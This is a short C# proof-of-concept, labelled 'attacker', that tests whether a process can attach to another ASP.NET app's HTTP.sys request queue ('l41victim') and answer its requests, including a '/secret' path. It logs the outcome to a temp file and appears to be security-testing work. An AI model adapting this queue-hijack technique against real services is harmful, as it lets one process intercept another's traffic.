using Microsoft.AspNetCore.Server.HttpSys;
using System.Text;

string mode = args.Length > 0 ? args[0] : "attach";
string log = Path.Combine(Path.GetTempPath(), "l41-attacker-result.txt");
void Log(string s)
{
    File.AppendAllText(log, s + Environment.NewLine);
    Console.WriteLine(s);
}
try { File.Delete(log); } catch { }
Log($"WHOAMI={Environment.UserName} mode={mode}");
Log("LOG=" + log);
try
{
    var builder = WebApplication.CreateBuilder(args);
    builder.WebHost.UseHttpSys(options =>
    {
        options.RequestQueueName = "l41victim";
        options.RequestQueueMode = mode == "createown" ? RequestQueueMode.Create : RequestQueueMode.Attach;
        if (mode == "createown") options.RequestQueueName = "l41attackerown";
        options.UrlPrefixes.Add("http://localhost:5141/");
    });
    var app = builder.Build();
    app.MapGet("/probe", () => "ATTACKER-RECEIVED-REQUEST");
    app.MapGet("/secret", () => "ATTACKER-RECEIVED-SECRET-PATH");
    Log("SERVER_STARTING mode=" + mode);
    app.Run();
    Log("SERVER_STARTED (unexpected: Run returned)");
}
catch (Exception e)
{
    Log("START_FAILED " + e.GetType().FullName + " :: " + (e.InnerException?.GetType().FullName + " " + e.InnerException?.Message));
    Log("EXCEPTION_MESSAGE=" + e.Message);
}
finally
{
    Log("DONE");
}
